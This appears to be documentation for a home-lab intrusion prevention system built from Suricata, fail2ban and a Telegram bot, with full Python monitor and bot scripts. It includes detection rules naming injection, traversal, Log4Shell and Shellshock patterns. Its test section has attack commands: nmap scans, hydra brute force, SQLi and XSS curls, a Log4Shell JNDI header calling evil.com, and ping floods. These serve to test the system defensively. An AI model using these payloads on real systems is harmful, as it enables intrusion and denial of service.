# 🛡️ Senitel — Suricata IPS + Telegram Bot
### Full Project Documentation — Ubuntu VM on VMware

> Note: This document describes the legacy inline NFQUEUE IPS design kept for reference.
> The active project deployment now uses IDS-first af-packet mode via `setup.sh`.

---

## 📋 Table of Contents

1. [Project Overview](#1-project-overview)
2. [Architecture](#2-architecture)
3. [Prerequisites](#3-prerequisites)
4. [VMware Configuration](#4-vmware-configuration)
5. [Install & Configure Suricata IPS](#5-install--configure-suricata-ips)
6. [Rules — Built-in + Custom](#6-rules--built-in--custom)
7. [fail2ban Integration](#7-fail2ban-integration)
8. [Telegram Bot Setup](#8-telegram-bot-setup)
9. [Main Monitor Script](#9-main-monitor-script)
10. [Telegram Command Bot](#10-telegram-command-bot)
11. [Systemd Services](#11-systemd-services)
12. [Persist iptables Rules](#12-persist-iptables-rules)
13. [Testing Attacks](#13-testing-attacks)
14. [Troubleshooting](#14-troubleshooting)
15. [Project File Structure](#15-project-file-structure)

---

## 1. Project Overview

This project turns an Ubuntu virtual machine (hosted on VMware) into a fully functional **Intrusion Prevention System (IPS)** that:

- **Detects** real-world attacks in live network traffic using Suricata
- **Blocks** malicious packets inline via iptables NFQUEUE
- **Bans** repeat offenders permanently using fail2ban
- **Alerts** you instantly on Telegram with attack details
- **Accepts commands** via Telegram to manage the IPS remotely (unban IPs, view stats, list recent alerts)

### Tech Stack

| Component | Tool | Purpose |
|---|---|---|
| IPS Engine | Suricata | Packet inspection & blocking |
| Firewall | iptables / NFQUEUE | Inline packet dropping |
| Persistent Banning | fail2ban | IP-level blocking |
| Alerting | Telegram Bot API | Real-time notifications |
| Command Interface | Telegram Bot | Remote IPS management |
| Language | Python 3 | Glue scripts |
| OS | Ubuntu 22.04 LTS | Host environment |
| Hypervisor | VMware Workstation | VM host |

---

## 2. Architecture

```
┌─────────────────────────────────────────────────────┐
│                  INTERNET / NETWORK                 │
└───────────────────────┬─────────────────────────────┘
                        │ Raw Traffic
                        ▼
┌─────────────────────────────────────────────────────┐
│              VMware Bridged NIC (ens33)              │
│           [Promiscuous Mode ENABLED]                 │
└───────────────────────┬─────────────────────────────┘
                        │
                        ▼
┌─────────────────────────────────────────────────────┐
│            iptables NFQUEUE (queue 0)               │
│     Forwards all INPUT/OUTPUT/FORWARD packets       │
└───────────────────────┬─────────────────────────────┘
                        │
                        ▼
┌─────────────────────────────────────────────────────┐
│               SURICATA IPS ENGINE                   │
│  ┌─────────────────┐   ┌─────────────────────────┐  │
│  │ Emerging Threats│   │   Custom Local Rules    │  │
│  │     Rules       │   │  (SSH, SQLi, XSS, etc.) │  │
│  └────────┬────────┘   └────────────┬────────────┘  │
│           └────────────┬────────────┘               │
│                        │                            │
│              ┌─────────▼─────────┐                  │
│              │  PASS / DROP /    │                  │
│              │  ALERT Decision   │                  │
│              └────┬──────────────┘                  │
│                   │                                 │
│          /var/log/suricata/eve.json                  │
└──────────────────┬──────────────────────────────────┘
                   │
        ┌──────────▼──────────┐
        │   Python Watcher    │
        │  (monitor.py)       │
        └──────────┬──────────┘
                   │
        ┌──────────▼──────────┐
        │  Auto-block via     │
        │  iptables if        │
        │  threshold exceeded │
        └──────────┬──────────┘
                   │
        ┌──────────▼──────────┐
        │  Telegram Bot API   │
        └──────┬──────────────┘
               │
    ┌──────────▼──────────────┐
    │  📱 Your Telegram App   │
    │  - Attack Alerts        │
    │  - Block Notifications  │
    │  - /unban /stats /list  │
    └─────────────────────────┘
```

---

## 3. Prerequisites

### System Requirements
- Ubuntu 22.04 LTS (VM)
- VMware Workstation 16+ (or Player)
- At least 2 GB RAM for VM
- 20 GB disk space
- Internet access from VM

### Software
```bash
sudo apt update && sudo apt upgrade -y
sudo apt install -y python3 python3-pip iptables curl wget git
pip3 install requests
```

---

## 4. VMware Configuration

### 4.1 Set Network Adapter to Bridged Mode
1. Open **VMware Workstation**
2. Go to **VM → Settings → Network Adapter**
3. Select **Bridged: Connected directly to the physical network**
4. Click **Configure Adapters** → select your active Windows NIC
5. Click **OK**

### 4.2 Enable Promiscuous Mode
1. In **VM Settings → Network Adapter → Advanced**
2. Check ✅ **Generate a new MAC address**
3. Check ✅ **Enable promiscuous mode** (if shown)

Or enable via VMware config file — add this line to the `.vmx` file:
```
ethernet0.noPromisc = "FALSE"
```

### 4.3 Find Your Network Interface in Ubuntu
```bash
ip a
# Look for: ens33, eth0, ens32, etc.
```

---

## 5. Install & Configure Suricata IPS

### 5.1 Install Suricata
```bash
sudo add-apt-repository ppa:oisf/suricata-stable -y
sudo apt update
sudo apt install suricata suricata-update -y
suricata --version
```

### 5.2 Configure suricata.yaml
```bash
sudo nano /etc/suricata/suricata.yaml
```

Key sections to edit:

```yaml
# --- HOME NETWORK ---
vars:
  address-groups:
    HOME_NET: "[192.168.1.0/24]"   # Change to your subnet
    EXTERNAL_NET: "!$HOME_NET"

# --- NFQUEUE MODE (IPS) ---
nfq:
  mode: accept
  failed-open: yes    # Allow traffic if Suricata dies (safety net)

# --- DISABLE af-packet, ENABLE nfq ---
# Comment out af-packet section
# af-packet:
#   - interface: ens33

# --- EVE JSON LOGGING ---
outputs:
  - eve-log:
      enabled: yes
      filetype: regular
      filename: /var/log/suricata/eve.json
      types:
        - alert:
            payload: yes
            payload-printable: yes
        - drop:
            alerts: yes
        - stats:
            totals: yes

# --- ACTION ORDER (drop takes priority) ---
action-order:
  - pass
  - drop
  - reject
  - alert

# --- RULES FILES ---
rule-files:
  - suricata.rules
  - local.rules
```

### 5.3 Configure iptables for NFQUEUE
```bash
# Route all traffic through Suricata queue 0
sudo iptables -I INPUT   -j NFQUEUE --queue-num 0
sudo iptables -I OUTPUT  -j NFQUEUE --queue-num 0
sudo iptables -I FORWARD -j NFQUEUE --queue-num 0

# Verify
sudo iptables -L -n --line-numbers
```

### 5.4 Update & Download Rules
```bash
sudo suricata-update
sudo suricata-update list-sources          # see available rule sources
sudo suricata-update enable-source et/open # enable Emerging Threats Open
sudo suricata-update
sudo systemctl restart suricata
```

### 5.5 Start Suricata in IPS Mode
```bash
# Edit startup mode
sudo nano /etc/default/suricata
```
Set:
```
LISTENMODE=nfqueue
NFQUEUE=0
```

```bash
sudo systemctl start suricata
sudo systemctl enable suricata
sudo systemctl status suricata
```

---

## 6. Rules — Built-in + Custom

### 6.1 Emerging Threats Rules (auto-downloaded)
Located at: `/var/lib/suricata/rules/suricata.rules`

Covers: malware, botnets, exploit kits, scanners, CVEs, and more.

### 6.2 Custom Local Rules
```bash
sudo nano /var/lib/suricata/rules/local.rules
```

Paste the following:

```
# ============================================
# LOCAL CUSTOM IPS RULES
# ============================================

# --- PORT SCAN DETECTION ---
drop tcp any any -> $HOME_NET any (msg:"PORT SCAN DETECTED"; flags:S; threshold: type threshold, track by_src, count 20, seconds 3; classtype:network-scan; sid:9000001; rev:1;)

# --- SSH BRUTE FORCE ---
drop tcp any any -> $HOME_NET 22 (msg:"SSH BRUTE FORCE ATTEMPT"; flow:to_server; threshold: type threshold, track by_src, count 5, seconds 60; classtype:attempted-admin; sid:9000002; rev:1;)

# --- FTP BRUTE FORCE ---
drop tcp any any -> $HOME_NET 21 (msg:"FTP BRUTE FORCE ATTEMPT"; flow:to_server,established; content:"USER"; threshold: type threshold, track by_src, count 5, seconds 30; sid:9000003; rev:1;)

# --- SQL INJECTION ---
drop http any any -> $HOME_NET any (msg:"SQL INJECTION - UNION SELECT"; flow:to_server,established; http.uri; content:"union"; nocase; content:"select"; nocase; distance:0; classtype:web-application-attack; sid:9000004; rev:1;)
drop http any any -> $HOME_NET any (msg:"SQL INJECTION - OR 1=1"; flow:to_server,established; http.uri; content:"' OR '1'='1"; classtype:web-application-attack; sid:9000005; rev:1;)
drop http any any -> $HOME_NET any (msg:"SQL INJECTION - DROP TABLE"; flow:to_server,established; http.uri; content:"drop table"; nocase; classtype:web-application-attack; sid:9000006; rev:1;)
drop http any any -> $HOME_NET any (msg:"SQL INJECTION - SLEEP BASED"; flow:to_server,established; http.uri; content:"sleep("; nocase; classtype:web-application-attack; sid:9000007; rev:1;)

# --- XSS ATTACKS ---
drop http any any -> $HOME_NET any (msg:"XSS ATTACK - SCRIPT TAG"; flow:to_server,established; http.uri; content:"<script>"; nocase; classtype:web-application-attack; sid:9000008; rev:1;)
drop http any any -> $HOME_NET any (msg:"XSS ATTACK - ONERROR"; flow:to_server,established; http.uri; content:"onerror="; nocase; sid:9000009; rev:1;)
drop http any any -> $HOME_NET any (msg:"XSS ATTACK - JAVASCRIPT URI"; flow:to_server,established; http.uri; content:"javascript:"; nocase; sid:9000010; rev:1;)

# --- DIRECTORY TRAVERSAL ---
drop http any any -> $HOME_NET any (msg:"DIRECTORY TRAVERSAL ATTEMPT"; flow:to_server,established; http.uri; content:"../"; classtype:web-application-attack; sid:9000011; rev:1;)
drop http any any -> $HOME_NET any (msg:"DIRECTORY TRAVERSAL - ETC PASSWD"; flow:to_server,established; http.uri; content:"/etc/passwd"; classtype:web-application-attack; sid:9000012; rev:1;)

# --- COMMAND INJECTION ---
drop http any any -> $HOME_NET any (msg:"COMMAND INJECTION ATTEMPT"; flow:to_server,established; http.uri; content:";cat "; nocase; classtype:web-application-attack; sid:9000013; rev:1;)
drop http any any -> $HOME_NET any (msg:"COMMAND INJECTION - WGET"; flow:to_server,established; http.uri; content:";wget "; nocase; sid:9000014; rev:1;)

# --- NMAP SCAN SIGNATURES ---
drop tcp any any -> $HOME_NET any (msg:"NMAP SYN SCAN"; flags:SF; classtype:network-scan; sid:9000015; rev:1;)
drop tcp any any -> $HOME_NET any (msg:"NMAP NULL SCAN"; flags:0; classtype:network-scan; sid:9000016; rev:1;)
drop tcp any any -> $HOME_NET any (msg:"NMAP XMAS SCAN"; flags:FPU; classtype:network-scan; sid:9000017; rev:1;)

# --- ICMP FLOOD ---
drop icmp any any -> $HOME_NET any (msg:"ICMP FLOOD ATTACK"; threshold: type threshold, track by_src, count 50, seconds 5; classtype:denial-of-service; sid:9000018; rev:1;)

# --- COMMON MALWARE / C2 PORTS ---
drop tcp any any -> $HOME_NET 4444  (msg:"METASPLOIT DEFAULT LISTENER PORT"; classtype:trojan-activity; sid:9000019; rev:1;)
drop tcp any any -> $HOME_NET 1337  (msg:"COMMON BACKDOOR PORT 1337"; classtype:trojan-activity; sid:9000020; rev:1;)
drop tcp any any -> $HOME_NET 31337 (msg:"COMMON BACKDOOR PORT 31337 (elitE)"; classtype:trojan-activity; sid:9000021; rev:1;)
drop tcp any any -> $HOME_NET 5554  (msg:"SASSER WORM PORT"; classtype:trojan-activity; sid:9000022; rev:1;)

# --- RDP BRUTE FORCE ---
drop tcp any any -> $HOME_NET 3389 (msg:"RDP BRUTE FORCE ATTEMPT"; flow:to_server; threshold: type threshold, track by_src, count 5, seconds 60; classtype:attempted-admin; sid:9000023; rev:1;)

# --- TELNET BRUTE FORCE ---
drop tcp any any -> $HOME_NET 23 (msg:"TELNET BRUTE FORCE"; flow:to_server; threshold: type threshold, track by_src, count 5, seconds 30; sid:9000024; rev:1;)

# --- LOG4SHELL (CVE-2021-44228) ---
drop http any any -> $HOME_NET any (msg:"LOG4SHELL JNDI EXPLOIT ATTEMPT"; flow:to_server,established; content:"${jndi:"; nocase; classtype:web-application-attack; sid:9000025; rev:1;)

# --- SHELLSHOCK (CVE-2014-6271) ---
drop http any any -> $HOME_NET any (msg:"SHELLSHOCK BASH EXPLOIT"; flow:to_server,established; http.header; content:"() {"; classtype:web-application-attack; sid:9000026; rev:1;)
```

### 6.3 Reload Rules
```bash
sudo kill -USR2 $(cat /var/run/suricata.pid)
# OR
sudo suricatasc -c reload-rules
```

---

## 7. fail2ban Integration

fail2ban reads `eve.json` and permanently bans repeat offenders via iptables.

### 7.1 Install
```bash
sudo apt install fail2ban -y
```

### 7.2 Create Suricata Filter
```bash
sudo nano /etc/fail2ban/filter.d/suricata.conf
```
```ini
[Definition]
failregex = .*"src_ip":"<HOST>".*"event_type":"alert".*
ignoreregex =
```

### 7.3 Create Suricata Jail
```bash
sudo nano /etc/fail2ban/jail.d/suricata.conf
```
```ini
[suricata]
enabled   = true
filter    = suricata
logpath   = /var/log/suricata/eve.json
maxretry  = 3
findtime  = 60
bantime   = 3600
action    = iptables-allports
```

### 7.4 Enable fail2ban
```bash
sudo systemctl restart fail2ban
sudo systemctl enable fail2ban
sudo fail2ban-client status suricata     # check jail status
sudo fail2ban-client status              # list all jails
```

---

## 8. Telegram Bot Setup

### 8.1 Create a Bot via BotFather
1. Open Telegram → search `@BotFather`
2. Send `/newbot`
3. Enter a name: e.g., `My IPS Bot`
4. Enter a username: e.g., `myips_alert_bot`
5. Copy the **Bot Token** (looks like `123456789:ABCdef...`)

### 8.2 Get Your Chat ID
1. Start a conversation with your new bot (send `/start`)
2. Open this URL in your browser:
```
https://api.telegram.org/bot<YOUR_TOKEN>/getUpdates
```
3. Find `"chat":{"id": XXXXXXX}` — that is your **Chat ID**

### 8.3 Test the Bot
```bash
curl -s -X POST "https://api.telegram.org/bot<TOKEN>/sendMessage" \
  -d chat_id="<CHAT_ID>" \
  -d text="IPS Bot is online!" \
  -d parse_mode="HTML"
```

---

## 9. Main Monitor Script

**File:** `/opt/senitel/monitor.py`

```python
#!/usr/bin/env python3
"""
Senitel Monitor — monitors eve.json and sends Telegram alerts.
Auto-blocks IPs that exceed the alert threshold.
"""

import json
import time
import requests
import subprocess
import logging
from collections import defaultdict
from datetime import datetime

# ============================================================
# CONFIGURATION
# ============================================================
BOT_TOKEN        = "YOUR_BOT_TOKEN_HERE"
CHAT_ID          = "YOUR_CHAT_ID_HERE"
EVE_LOG          = "/var/log/suricata/eve.json"
ALERT_SEVERITY   = [1, 2]          # 1=critical, 2=high only
BLOCK_THRESHOLD  = 5               # auto-ban after N alerts
WHITELIST_IPS    = [
    "127.0.0.1",
    "192.168.1.1",                 # add your router / trusted IPs
]
LOG_FILE         = "/opt/senitel/monitor.log"
BLOCKED_IPS_FILE = "/opt/senitel/blocked_ips.json"

# ============================================================
# LOGGING
# ============================================================
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    handlers=[
        logging.FileHandler(LOG_FILE),
        logging.StreamHandler()
    ]
)
log = logging.getLogger(__name__)

# In-memory state
ip_alert_count = defaultdict(int)

# ============================================================
# HELPERS
# ============================================================

def load_blocked_ips():
    try:
        with open(BLOCKED_IPS_FILE, "r") as f:
            return json.load(f)
    except (FileNotFoundError, json.JSONDecodeError):
        return {}

def save_blocked_ips(data):
    with open(BLOCKED_IPS_FILE, "w") as f:
        json.dump(data, f, indent=2)

def send_telegram(message):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    try:
        r = requests.post(url, json={
            "chat_id": CHAT_ID,
            "text": message,
            "parse_mode": "HTML"
        }, timeout=10)
        r.raise_for_status()
    except Exception as e:
        log.error(f"Telegram send failed: {e}")

def block_ip(ip):
    if ip in WHITELIST_IPS:
        log.warning(f"Attempted to block whitelisted IP {ip} — skipped.")
        return False
    try:
        subprocess.run(
            ["iptables", "-I", "INPUT", "-s", ip, "-j", "DROP"],
            check=True, capture_output=True
        )
        blocked = load_blocked_ips()
        blocked[ip] = datetime.now().isoformat()
        save_blocked_ips(blocked)
        log.info(f"Blocked IP: {ip}")
        return True
    except subprocess.CalledProcessError as e:
        log.error(f"iptables block failed for {ip}: {e}")
        return False

def format_alert(event, blocked=False):
    alert  = event.get("alert", {})
    sev    = alert.get("severity", "?")
    src    = event.get("src_ip", "?")
    dst    = event.get("dest_ip", "?")
    dport  = event.get("dest_port", "?")
    proto  = event.get("proto", "?")

    sev_icon = "🔴" if sev == 1 else "🟠" if sev == 2 else "🟡"
    action   = "🚫 <b>BLOCKED</b>" if blocked else "🚨 <b>ALERT</b>"

    return (
        f"{action} — Senitel IPS\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"📌 <b>Signature:</b> {alert.get('signature', 'N/A')}\n"
        f"📂 <b>Category:</b> {alert.get('category', 'N/A')}\n"
        f"{sev_icon} <b>Severity:</b> {sev}\n"
        f"🔴 <b>Attacker IP:</b> <code>{src}</code>\n"
        f"🎯 <b>Target:</b> {dst}:{dport}\n"
        f"🔗 <b>Protocol:</b> {proto}\n"
        f"🕒 <b>Time:</b> {event.get('timestamp', 'N/A')}\n"
        + (f"\n⛔ <b>IP {src} has been permanently BANNED</b>" if blocked else "")
    )

# ============================================================
# MAIN LOOP
# ============================================================

def tail_eve_log():
    log.info("Senitel Monitor started.")
    send_telegram(
        "✅ <b>Senitel Monitor ONLINE</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Your system is now actively protected.\n"
        "Send /help to see available commands."
    )

    with open(EVE_LOG, "r") as f:
        f.seek(0, 2)   # seek to end
        while True:
            line = f.readline()
            if not line:
                time.sleep(0.3)
                continue
            try:
                event = json.loads(line.strip())
                if event.get("event_type") != "alert":
                    continue

                sev    = event.get("alert", {}).get("severity", 99)
                src_ip = event.get("src_ip", "unknown")

                if sev not in ALERT_SEVERITY:
                    continue

                ip_alert_count[src_ip] += 1
                blocked = False

                if ip_alert_count[src_ip] >= BLOCK_THRESHOLD:
                    blocked = block_ip(src_ip)
                    if blocked:
                        ip_alert_count[src_ip] = 0

                msg = format_alert(event, blocked)
                send_telegram(msg)
                log.info(f"[{'BLOCK' if blocked else 'ALERT'}] {src_ip} — {event['alert']['signature']}")

            except (json.JSONDecodeError, KeyError) as e:
                log.debug(f"Parse error: {e}")

if __name__ == "__main__":
    tail_eve_log()
```

---

## 10. Telegram Command Bot

**File:** `/opt/senitel/bot.py`

This runs as a **separate service** that polls for Telegram messages and responds to commands.

```python
#!/usr/bin/env python3
"""
Senitel Command Bot — Telegram bot for remote IPS management.

Commands:
  /help        - Show available commands
  /status      - Show Senitel & fail2ban service status
  /stats       - Show alert counts and blocked IPs summary
  /blocked     - List all currently blocked IPs
  /unban <ip>  - Unban a specific IP address
  /recent      - Show last 5 alerts from eve.json
  /topattackers - Show top 5 attacking IPs
  /banlist     - Show fail2ban banned IPs
  /reload      - Reload Suricata rules
"""

import json
import time
import requests
import subprocess
import logging
from datetime import datetime
from collections import Counter
from pathlib import Path

# ============================================================
# CONFIGURATION — keep in sync with monitor.py
# ============================================================
BOT_TOKEN        = "YOUR_BOT_TOKEN_HERE"
CHAT_ID          = "YOUR_CHAT_ID_HERE"
EVE_LOG          = "/var/log/suricata/eve.json"
BLOCKED_IPS_FILE = "/opt/senitel/blocked_ips.json"
LOG_FILE         = "/opt/senitel/bot.log"
POLL_INTERVAL    = 2      # seconds between Telegram API polls
MAX_RECENT       = 5      # alerts to show for /recent

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    handlers=[
        logging.FileHandler(LOG_FILE),
        logging.StreamHandler()
    ]
)
log = logging.getLogger(__name__)

# ============================================================
# TELEGRAM API HELPERS
# ============================================================

def send_message(text, chat_id=CHAT_ID):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    try:
        r = requests.post(url, json={
            "chat_id": chat_id,
            "text": text,
            "parse_mode": "HTML"
        }, timeout=10)
        r.raise_for_status()
    except Exception as e:
        log.error(f"Send message failed: {e}")

def get_updates(offset=None):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates"
    params = {"timeout": 30}
    if offset:
        params["offset"] = offset
    try:
        r = requests.get(url, params=params, timeout=35)
        return r.json().get("result", [])
    except Exception as e:
        log.error(f"getUpdates failed: {e}")
        return []

# ============================================================
# COMMAND HANDLERS
# ============================================================

def cmd_help():
    return (
        "🛡️ <b>Senitel Bot — Commands</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "/help         — This help message\n"
        "/status       — Service status\n"
        "/stats        — Alert & block statistics\n"
        "/blocked      — List blocked IPs\n"
        "/unban &lt;ip&gt;  — Unban an IP address\n"
        "/recent       — Last 5 alerts\n"
        "/topattackers — Top 5 attacking IPs\n"
        "/banlist      — fail2ban banned IPs\n"
        "/reload       — Reload Suricata rules\n"
    )

def cmd_status():
    def svc_status(name):
        try:
            r = subprocess.run(
                ["systemctl", "is-active", name],
                capture_output=True, text=True
            )
            state = r.stdout.strip()
            return "✅ Running" if state == "active" else f"❌ {state}"
        except Exception:
            return "❓ Unknown"

    suricata_status = svc_status("suricata")
    fail2ban_status = svc_status("fail2ban")
    monitor_status  = svc_status("senitel-monitor")

    # Count total alerts in last 100 lines of eve.json
    alert_count = 0
    try:
        result = subprocess.run(
            ["tail", "-n", "1000", EVE_LOG],
            capture_output=True, text=True
        )
        for line in result.stdout.splitlines():
            try:
                if json.loads(line).get("event_type") == "alert":
                    alert_count += 1
            except Exception:
                pass
    except Exception:
        pass

    blocked_count = len(load_blocked_ips())

    return (
        "📊 <b>Senitel System Status</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"🛡️ <b>Suricata:</b>   {suricata_status}\n"
        f"🔒 <b>fail2ban:</b>   {fail2ban_status}\n"
        f"🤖 <b>Monitor:</b>    {monitor_status}\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"🚨 <b>Recent Alerts:</b>  {alert_count} (last 1000 events)\n"
        f"⛔ <b>Blocked IPs:</b>    {blocked_count}\n"
        f"🕒 <b>Checked:</b> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
    )

def load_blocked_ips():
    try:
        with open(BLOCKED_IPS_FILE, "r") as f:
            return json.load(f)
    except (FileNotFoundError, json.JSONDecodeError):
        return {}

def cmd_blocked():
    blocked = load_blocked_ips()
    if not blocked:
        return "✅ No IPs are currently blocked."
    lines = ["⛔ <b>Blocked IPs</b>\n━━━━━━━━━━━━━━━━━━━━"]
    for ip, ts in list(blocked.items())[:20]:
        lines.append(f"🔴 <code>{ip}</code>  — {ts[:16]}")
    if len(blocked) > 20:
        lines.append(f"\n... and {len(blocked) - 20} more.")
    return "\n".join(lines)

def cmd_unban(ip):
    ip = ip.strip()
    if not ip:
        return "⚠️ Usage: /unban &lt;ip_address&gt;"

    # Remove from iptables
    try:
        subprocess.run(
            ["iptables", "-D", "INPUT", "-s", ip, "-j", "DROP"],
            check=True, capture_output=True
        )
    except subprocess.CalledProcessError:
        return f"⚠️ IP <code>{ip}</code> was not found in iptables rules."

    # Remove from blocked_ips.json
    blocked = load_blocked_ips()
    if ip in blocked:
        del blocked[ip]
        with open(BLOCKED_IPS_FILE, "w") as f:
            json.dump(blocked, f, indent=2)

    # Also unban from fail2ban
    try:
        subprocess.run(
            ["fail2ban-client", "set", "suricata", "unbanip", ip],
            capture_output=True
        )
    except Exception:
        pass

    return f"✅ IP <code>{ip}</code> has been <b>unbanned</b> successfully."

def cmd_recent():
    alerts = []
    try:
        result = subprocess.run(
            ["tail", "-n", "5000", EVE_LOG],
            capture_output=True, text=True
        )
        for line in result.stdout.splitlines():
            try:
                event = json.loads(line)
                if event.get("event_type") == "alert":
                    alerts.append(event)
            except Exception:
                pass
    except Exception:
        return "❌ Could not read eve.json"

    if not alerts:
        return "✅ No recent alerts found."

    recent = alerts[-MAX_RECENT:]
    lines  = [f"🚨 <b>Last {len(recent)} Alerts</b>\n━━━━━━━━━━━━━━━━━━━━"]
    for e in reversed(recent):
        sig  = e.get("alert", {}).get("signature", "N/A")[:50]
        src  = e.get("src_ip", "?")
        ts   = e.get("timestamp", "")[:16]
        lines.append(f"• <code>{src}</code> → {sig}\n  🕒 {ts}")
    return "\n\n".join(lines)

def cmd_top_attackers():
    src_ips = []
    try:
        result = subprocess.run(
            ["tail", "-n", "10000", EVE_LOG],
            capture_output=True, text=True
        )
        for line in result.stdout.splitlines():
            try:
                event = json.loads(line)
                if event.get("event_type") == "alert":
                    src_ips.append(event.get("src_ip", ""))
            except Exception:
                pass
    except Exception:
        return "❌ Could not read eve.json"

    if not src_ips:
        return "✅ No attack data found."

    counter = Counter(src_ips).most_common(5)
    lines   = ["🏴‍☠️ <b>Top 5 Attacking IPs</b>\n━━━━━━━━━━━━━━━━━━━━"]
    for i, (ip, count) in enumerate(counter, 1):
        lines.append(f"{i}. <code>{ip}</code> — {count} alerts")
    return "\n".join(lines)

def cmd_banlist():
    try:
        result = subprocess.run(
            ["fail2ban-client", "status", "suricata"],
            capture_output=True, text=True
        )
        output = result.stdout
        return f"🔒 <b>fail2ban — Senitel Jail</b>\n━━━━━━━━━━━━━━━━━━━━\n<pre>{output}</pre>"
    except Exception as e:
        return f"❌ fail2ban query failed: {e}"

def cmd_reload():
    try:
        subprocess.run(
            ["suricatasc", "-c", "reload-rules"],
            check=True, capture_output=True
        )
        return "✅ Senitel detection rules reloaded successfully."
    except subprocess.CalledProcessError:
        # Fallback: send SIGUSR2
        try:
            pid_file = Path("/var/run/suricata.pid")
            if pid_file.exists():
                pid = pid_file.read_text().strip()
                subprocess.run(["kill", "-USR2", pid], check=True)
                return "✅ Senitel rules reloaded via SIGUSR2."
        except Exception:
            pass
        return "❌ Rule reload failed. Check Suricata service."

# ============================================================
# COMMAND DISPATCHER
# ============================================================

def dispatch(text):
    text = text.strip()
    if text.startswith("/help"):
        return cmd_help()
    elif text.startswith("/status"):
        return cmd_status()
    elif text.startswith("/stats"):
        return cmd_status()
    elif text.startswith("/blocked"):
        return cmd_blocked()
    elif text.startswith("/unban"):
        parts = text.split(maxsplit=1)
        ip = parts[1] if len(parts) > 1 else ""
        return cmd_unban(ip)
    elif text.startswith("/recent"):
        return cmd_recent()
    elif text.startswith("/topattackers"):
        return cmd_top_attackers()
    elif text.startswith("/banlist"):
        return cmd_banlist()
    elif text.startswith("/reload"):
        return cmd_reload()
    else:
        return "❓ Unknown command. Send /help to see available commands."

# ============================================================
# POLLING LOOP
# ============================================================

def run_bot():
    log.info("Senitel Command Bot started.")
    send_message(
        "🛡️ <b>Senitel Bot ONLINE</b>\n"
        "Send /help to see available commands."
    )
    offset = None
    while True:
        try:
            updates = get_updates(offset)
            for update in updates:
                offset = update["update_id"] + 1
                msg = update.get("message", {})
                chat_id = str(msg.get("chat", {}).get("id", ""))
                text    = msg.get("text", "")

                # Security: only respond to your own chat ID
                if chat_id != str(CHAT_ID):
                    log.warning(f"Ignored message from unknown chat_id: {chat_id}")
                    continue

                if text:
                    log.info(f"Command received: {text}")
                    reply = dispatch(text)
                    send_message(reply, chat_id)

            time.sleep(POLL_INTERVAL)
        except KeyboardInterrupt:
            log.info("Senitel Bot stopped.")
            break
        except Exception as e:
            log.error(f"Bot loop error: {e}")
            time.sleep(5)

if __name__ == "__main__":
    run_bot()
```

---

## 11. Systemd Services

### 11.1 Setup Script (run once)
```bash
sudo mkdir -p /opt/senitel
sudo cp monitor.py /opt/senitel/monitor.py
sudo cp bot.py     /opt/senitel/bot.py
sudo chmod +x /opt/senitel/monitor.py /opt/senitel/bot.py
sudo touch /opt/senitel/blocked_ips.json
echo "{}" | sudo tee /opt/senitel/blocked_ips.json
```

### 11.2 Monitor Service
```bash
sudo nano /etc/systemd/system/senitel-monitor.service
```
```ini
[Unit]
Description=Senitel IPS Alert Monitor
After=suricata.service network.target

[Service]
ExecStart=/usr/bin/python3 /opt/senitel/monitor.py
Restart=always
RestartSec=5
User=root
StandardOutput=journal
StandardError=journal

[Install]
WantedBy=multi-user.target
```

### 11.3 Command Bot Service
```bash
sudo nano /etc/systemd/system/senitel-bot.service
```
```ini
[Unit]
Description=Senitel Telegram Command Bot
After=suricata.service network.target

[Service]
ExecStart=/usr/bin/python3 /opt/senitel/bot.py
Restart=always
RestartSec=5
User=root
StandardOutput=journal
StandardError=journal

[Install]
WantedBy=multi-user.target
```

### 11.4 Enable All Services
```bash
sudo systemctl daemon-reload

sudo systemctl enable suricata
sudo systemctl enable senitel-monitor
sudo systemctl enable senitel-bot
sudo systemctl enable fail2ban

sudo systemctl start senitel-monitor
sudo systemctl start senitel-bot

# Verify
sudo systemctl status senitel-monitor
sudo systemctl status senitel-bot
```

---

## 12. Persist iptables Rules

```bash
sudo apt install iptables-persistent -y
sudo netfilter-persistent save     # save current rules
sudo netfilter-persistent reload   # reload on boot

# Manually verify saved rules
cat /etc/iptables/rules.v4
```

---

## 13. Testing Attacks

> ⚠️ Only test on your own network/machines. Never attack third-party systems.

### 13.1 Port Scan (from another VM or Windows host)
```bash
# Install nmap on attacker
sudo apt install nmap -y

# SYN scan (should trigger NMAP rules)
nmap -sS 192.168.1.100

# Full aggressive scan
nmap -A 192.168.1.100
```

### 13.2 SSH Brute Force
```bash
sudo apt install hydra -y
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.100
```

### 13.3 Web Attack Simulation (needs a web server on VM)
```bash
sudo apt install apache2 -y

# SQL Injection test
curl "http://192.168.1.100/?id=1'+UNION+SELECT+1,2--"

# XSS test
curl "http://192.168.1.100/?q=<script>alert(1)</script>"

# Directory traversal
curl "http://192.168.1.100/?file=../../etc/passwd"

# Log4Shell simulation
curl -H 'User-Agent: ${jndi:ldap://evil.com/x}' http://192.168.1.100/
```

### 13.4 ICMP Flood
```bash
# From Windows host CMD:
ping -l 65500 -t 192.168.1.100

# Or from Linux:
ping -f -s 65500 192.168.1.100
```

### 13.5 Monitor Alerts in Real Time
```bash
# Watch eve.json
sudo tail -f /var/log/suricata/eve.json | python3 -c "
import sys, json
for line in sys.stdin:
    try:
        e = json.loads(line)
        if e.get('event_type') == 'alert':
            print(f\"[ALERT] {e['src_ip']} -> {e['alert']['signature']}\")
    except: pass
"

# Check blocked IPs
sudo iptables -L INPUT -n | grep DROP

# Monitor bot logs
sudo journalctl -fu senitel-bot
sudo journalctl -fu senitel-monitor
```

---

## 14. Troubleshooting

| Problem | Cause | Fix |
|---|---|---|
| Suricata not starting | NFQUEUE conflict | Check `sudo systemctl status suricata` logs |
